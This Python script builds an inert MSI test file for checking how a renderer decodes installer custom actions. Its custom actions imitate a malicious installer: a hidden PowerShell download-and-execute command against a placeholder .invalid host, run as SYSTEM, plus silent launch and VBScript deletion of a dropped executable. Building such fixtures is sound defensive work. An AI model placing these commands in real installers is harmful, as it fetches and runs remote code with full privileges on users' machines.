#!/usr/bin/env python3
# scripts/misc/generate_msi_custom_action_example.py — an inert MSI whose
# custom actions do what a malicious installer's do, in a real database
# (string pool, _Columns, CustomAction and Property tables), so the
# renderer's custom-action decoding is exercised end to end.
#
#   examples/windows-installers/script-custom-action.msi
#     SetRunPayload  (51)      sets the command line WiX's QuietExec runs:
#                               powershell -w hidden IEX(…DownloadString(…))
#     RunPayload     (0x0c01)  WixCA!WixQuietExec64, deferred, as SYSTEM
#     LaunchDropped  (34)      "[TempFolder]update.exe" /silent
#     Cleanup        (38)      VBScript text in Target (WScript.Shell Run)
#     SetInstallDir  (51)      an ordinary property set
#
# Nothing here runs: the hosts are .invalid, the file is never installed.
# Output is deterministic.
#
# Run from the repo root:
#     python scripts/misc/generate_msi_custom_action_example.py
import pathlib
import struct
import sys

HERE = pathlib.Path(__file__).resolve().parent
ROOT = HERE.parent.parent
sys.path.insert(0, str(HERE))
from generate_ole_embedding_examples import cfb_tree  # noqa: E402
from generate_inner_scan_examples import msi_name, MSI_CLSID  # noqa: E402

# Column types (msi.h): string 0x0D00 | width, nullable 0x1000, key 0x2000;
# integers 0x0100 | width (2 or 4).
S72_KEY = 0x2D48
I2 = 0x0502
S72_NULL = 0x1D48
S255_NULL = 0x1DFF
I4_NULL = 0x1104
S0_NULL = 0x1F00          # Property.Value (localisable string, any length)
S72_KEY_PROP = 0x2D48

SCHEMA = {
    'CustomAction': [('Action', S72_KEY), ('Type', I2), ('Source', S72_NULL), ('Target', S255_NULL),
                     ('ExtendedType', I4_NULL)],
    'Property': [('Property', S72_KEY_PROP), ('Value', S0_NULL)],
}

PS = ('"[System64Folder]WindowsPowerShell\\v1.0\\powershell.exe" -NoProfile -WindowStyle Hidden -Command '
      '"IEX (New-Object Net.WebClient).DownloadString(\'https://stage.example.invalid/update.ps1\')"')
VBS = ('Set s = CreateObject("WScript.Shell")\r\n'
       's.Run "cmd /c del /q %TEMP%\\update.exe", 0, False\r\n')

CUSTOM_ACTIONS = [
    ('SetRunPayload', 0x0033, 'RunPayload', PS),
    ('RunPayload', 0x0C01, 'WixCA', 'WixQuietExec64'),
    ('LaunchDropped', 0x0022, 'TempFolder', '"[TempFolder]update.exe" /silent'),
    ('Cleanup', 0x0026, None, VBS),
    ('SetInstallDir', 0x0033, 'INSTALLDIR', '[ProgramFilesFolder]Example'),
]
PROPERTIES = [('ProductName', 'Example Updater'), ('Manufacturer', 'Example'), ('ProductVersion', '1.0.0')]


class Pool:
    def __init__(self):
        self.strings = ['']
        self.index = {}

    def id(self, s):
        if s is None:
            return 0
        if s not in self.index:
            self.index[s] = len(self.strings)
            self.strings.append(s)
        return self.index[s]

    def streams(self):
        data = b''.join(s.encode('utf-8') for s in self.strings[1:])
        pool = struct.pack('<I', 1252)            # codepage; 2-byte string refs
        for s in self.strings[1:]:
            pool += struct.pack('<HH', len(s.encode('utf-8')), 1)
        return pool, data


def table(pool, cols, rows):
    """Column-major table stream: each column's cells for every row."""
    out = b''
    for c, (_, typ) in enumerate(cols):
        for r in rows:
            v = r[c]
            if typ & 0x0800:
                out += struct.pack('<H', pool.id(v))
            elif (typ & 0xFF) <= 2:
                out += struct.pack('<H', 0 if v is None else (v ^ 0x8000) & 0xFFFF)
            else:
                out += struct.pack('<I', 0 if v is None else (v ^ 0x80000000) & 0xFFFFFFFF)
    return out


def make() -> bytes:
    pool = Pool()
    ca = table(pool, SCHEMA['CustomAction'], [(a, t, s, tg, None) for a, t, s, tg in CUSTOM_ACTIONS])
    prop = table(pool, SCHEMA['Property'], PROPERTIES)
    col_rows = [(t, i + 1, name, typ) for t, cols in SCHEMA.items() for i, (name, typ) in enumerate(cols)]
    columns = table(pool, [('Table', 0x2D40), ('Number', I2), ('Name', 0x2D40), ('Type', I2)], col_rows)
    tables = table(pool, [('Name', 0x2D40)], [(t,) for t in SCHEMA])
    string_pool, string_data = pool.streams()
    return cfb_tree([
        (msi_name('_StringPool', True), string_pool),
        (msi_name('_StringData', True), string_data),
        (msi_name('_Tables', True), tables),
        (msi_name('_Columns', True), columns),
        (msi_name('CustomAction', True), ca),
        (msi_name('Property', True), prop),
    ], MSI_CLSID)


def main() -> None:
    out = ROOT / 'examples' / 'windows-installers' / 'script-custom-action.msi'
    data = make()
    out.write_bytes(data)
    sys.stdout.write(f'Wrote {out.relative_to(ROOT)}  ({len(data)} bytes)\n')


if __name__ == '__main__':
    main()
